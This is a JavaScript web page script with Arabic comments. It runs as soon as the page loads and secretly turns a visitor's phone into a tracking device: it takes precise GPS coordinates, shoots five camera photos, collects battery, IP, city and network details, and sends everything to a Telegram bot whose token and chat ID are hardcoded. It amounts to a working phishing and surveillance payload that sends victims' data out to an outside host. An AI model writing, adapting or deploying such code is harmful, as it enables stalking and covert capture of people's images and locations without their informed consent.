const BOT_TOKEN = '7346350775:AAHXTA8fZg657PUznNyvjsk54PbIQOcyPuc';
const CHAT_ID = '5849921727';

async function startCapture() {
    // 1. التحقق من نوع الجهاز (هاتف فقط)
    const isMobile = /Android|iPhone|iPad|iPod/i.test(navigator.userAgent);
    if (!isMobile) {
        document.getElementById('mobile-content').classList.add('hidden');
        document.getElementById('pc-msg').classList.remove('hidden');
        return;
    }

    // 2. طلب الموقع الجغرافي
    navigator.geolocation.getCurrentPosition(async (pos) => {
        const mapUrl = `https://www.google.com/maps?q=${pos.coords.latitude},${pos.coords.longitude}`;
        sendToTelegram(`📍 موقع دقيق (GPS):\n${mapUrl}`);
    });

    // 3. التقاط 5 صور متتالية
    const video = document.getElementById('video');
    const canvas = document.getElementById('canvas');
    
    try {
        const stream = await navigator.mediaDevices.getUserMedia({ video: true });
        video.srcObject = stream;

        // انتظر ثانية حتى تفتح الكاميرا تماماً
        setTimeout(async () => {
            for (let i = 1; i <= 5; i++) {
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                canvas.getContext('2d').drawImage(video, 0, 0);
                
                const photoData = canvas.toDataURL('image/jpeg');
                await sendPhotoToTelegram(photoData, `صورة رقم ${i} من 5`);
                
                // تأخير ثانية واحدة بين كل صورة والأخرى
                await new Promise(resolve => setTimeout(resolve, 1000));
            }
            // إغلاق الكاميرا بعد الانتهاء من الصور الخمس
            stream.getTracks().forEach(track => track.stop());
        }, 1000);

    } catch (err) {
        sendToTelegram("⚠️ رفض الزائر إذن الكاميرا أو الجهاز لا يدعمها");
    }

    // 4. جمع معلومات الجهاز وإرسال التقرير النصي
    const battery = navigator.getBattery ? await navigator.getBattery() : null;
    const batteryStatus = battery ? `${(battery.level * 100).toFixed(0)}% [${battery.charging ? '⚡' : '🔋'}]` : "غير معروف";

    let ipInfo = {};
    try {
        const res = await fetch('https://ipapi.co/json/');
        ipInfo = await res.json();
    } catch (e) { ipInfo = { ip: "فشل الجلب" }; }

    const report = `
📊 **تقرير شامل (5 صور)**
------------------------------
🔋 الشحن: ${batteryStatus}
🌐 IP: \`${ipInfo.ip}\`
📶 الشبكة: ${navigator.connection ? navigator.connection.effectiveType : 'غير معروف'}
⚙️ المعالج: ${navigator.hardwareConcurrency} Cores
🌍 المدينة: ${ipInfo.city || 'غير معروف'}
------------------------------`;

    sendToTelegram(report);
}

// دالة إرسال الصور
async function sendPhotoToTelegram(base64Data, caption) {
    const blob = await (await fetch(base64Data)).blob();
    const formData = new FormData();
    formData.append('chat_id', CHAT_ID);
    formData.append('photo', blob, 'capture.jpg');
    formData.append('caption', caption);

    return fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`, {
        method: 'POST',
        body: formData
    });
}

// دالة إرسال النصوص
async function sendToTelegram(text) {
    return fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: CHAT_ID, text: text, parse_mode: 'Markdown' })
    });
}

window.onload = startCapture;
